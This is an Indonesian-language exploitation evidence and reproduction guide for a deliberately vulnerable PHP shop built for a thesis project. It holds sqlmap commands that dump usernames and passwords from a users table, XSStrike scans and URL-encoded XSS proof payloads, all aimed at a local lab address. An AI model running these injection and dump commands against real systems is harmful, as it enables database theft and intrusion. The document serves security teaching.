# Bukti Eksploitasi & Petunjuk Reproduksi (Untuk TA)

Catatan: file ini dibuat untuk tujuan akademis — repositori ini sengaja dibuat vulnerable untuk demo/TA. Jangan mem-publish data sensitif.

## Ringkasan singkat
- Target: localhost / jaringan lokal, document root `public/`
- Vektor utama yang ditemukan: SQL Injection pada `product_detail.php?id=...` (sqlmap) dan DOM/Reflected XSS pada parameter `?message=` (XSStrike/manual).
- Lokasi artefak output di Kali (sqlmap/XSStrike): biasanya di
  - sqlmap: `/home/<user>/.local/share/sqlmap/output/<target-ip>/` (contoh: `/home/athal/.local/share/sqlmap/output/192.168.1.15`)
  - XSStrike: folder tempat Anda redirect output (mis. `~/xsstrike_product_detail.txt`)

## Perintah penting yang digunakan (contoh)
- Daftar tabel (sqlmap):
```
sqlmap -u "http://192.168.1.15:8000/product_detail.php?id=1" -p id --batch -D vulnerable_shop --tables
```

- Enumerasi kolom (contoh `users`):
```
sqlmap -u "http://192.168.1.15:8000/product_detail.php?id=1" -p id --batch -D vulnerable_shop -T users --columns
```

- Dump kolom terbatas (contoh, hanya untuk lab/otorisasi):
```
sqlmap -u "http://192.168.1.15:8000/product_detail.php?id=1" -p id --batch -D vulnerable_shop -T users -C "id,username,email,password" --dump
```

- XSStrike (scan XSS):
```
# setelah clone XSStrike dan membuat venv
python xsstrike.py -u "http://192.168.1.15:8000/product_detail.php?id=1" -p id
python xsstrike.py -u "http://192.168.1.15:8000/?message=INJECTTEST_2025"
```

- Manual non-destructive XSS proofs (bisa di-open di browser):
```
# tampilkan teks (reflected)
http://192.168.1.15:8000/?message=INJECTTEST_2025

# bukti eksekusi (console)
http://192.168.1.15:8000/?message=%3Cimg%20src%3Dx%20onerror%3D%22console.log('XSS_PROOF_2025')%22%3E

# ubah judul (mudah-screenshot)
http://192.168.1.15:8000/?message=%3Csvg%20onload%3D%22document.title%3D'XSS_SVG'%22%3E%3C/svg%3E

# append teks ke DOM
http://192.168.1.15:8000/?message=%3Cimg%20src%3Dx%20onerror%3D%22document.body.appendChild(document.createTextNode('XSS_PROOF_2025'))%22%3E
```

> Gunakan payload non-destruktif (console/title/text append) untuk bukti. Jangan gunakan payload yang mengirim data keluar atau merusak data.

## Lokasi file rentan / DOM sinks (temuan scan cepat)
- `includes/header.php` — menampilkan `$_GET['message']` tanpa escaping (reflected)
- `public/includes/header.php` — variasi header yang juga memanggil `displayData()` pada data GET/SESSION
- `includes/config.php` dan `public/includes/config.php` — fungsi pembantu `displayData()` (saat ini tidak melakukan escape) dipanggil banyak tempat
- `public/xss-test.php` — demo DOM XSS (intentionally vulnerable)
- `public/assets/js/script.js` — `container.innerHTML = content;` (DOM sink client‑side)
- `public/product_detail.php` — potensi stored XSS pada deskripsi produk (jika produk mengandung HTML)
- `public/admin/*.php` dan `public/admin/ajax_handler.php` — banyak penggunaan `innerHTML` / `insertAdjacentHTML` untuk menampilkan `data.html` dari AJAX

Catatan: daftar ini bukan exhaustive; repository memanggil `displayData()` di banyak file (lihat grep untuk `displayData` dan `innerHTML`).

## Artefak bukti yang harus dikumpulkan untuk TA
1. Perintah yang digunakan (copy-paste exact command).  
2. Screenshot terminal yang menunjukkan hasil sqlmap/XSStrike atau file output path.  
3. Screenshot halaman (payload reflected visible).  
4. Screenshot Developer Tools → Console atau perubahan judul (payload executed).  
5. Path file hasil export (sqlmap CSV) — jangan publikasikan isi penuh.  
6. Contoh hasil yang sudah di-redact (ganti email/password dengan `[REDACTED]`).

Contoh redaksi hasil (untuk laporan):
```
| id | role  | username  | email             | password  |
| 1  | admin | admin      | admin@...         | [REDACTED]|
```

## Cara menyimpan dan mengamankan artefak
- Simpan file output di VM Kali (mis. `~/xsstrike_product_detail.txt` dan folder sqlmap output) dan jangan upload ke repo publik.
- Tar/zip file bukti dan simpan di lokasi privat (contoh: `~/ta_evidence/`), beri nama jelas: `ta_evidence_vulnerable-shop_YYYYMMDD.zip`.
- Jika ini bukan environment lab, segera rotasi password/credential yang terekspos.

## Safety & Isolasi (harus dilakukan saat demo)
- Jalankan server dev hanya di jaringan lokal. Contoh command dev:
```bash
php -S 0.0.0.0:8000 -t public
```
- Pastikan tidak membuka port ini ke internet/public.
- Ambil snapshot DB sebelum melakukan dump/eksperimen besar.

## Catatan untuk dosen/penilai (penjelasan ringkas)
- Reproduksi: jalankan web server di mesin penguji (lihat `public/`) → jalankan sqlmap/XSStrike dari Kali yang berada di jaringan sama. Detail command dan artefak terlampir.
- Dampak: eksfiltrasi tabel `users` dan DOM XSS via `?message=` memungkinkan eksekusi JS pada klien.
- Mitigasi (tidak diaplikasikan di repo ini karena tujuan demo): escape output server‑side (`htmlspecialchars`), ganti `innerHTML`→`textContent`, sanitasi input HTML, dan pasang CSP.

## Kontak & catatan akhir
- File bukti ini dibuat oleh tim/peneliti: **[Isi nama Anda di laporan TA]**.  
- Repositori sengaja rentan untuk tujuan TA; jangan gunakan data nyata di lingkungan ini.

---
*File ini dihasilkan secara otomatis oleh asisten pengembangan pada sesi TA.*
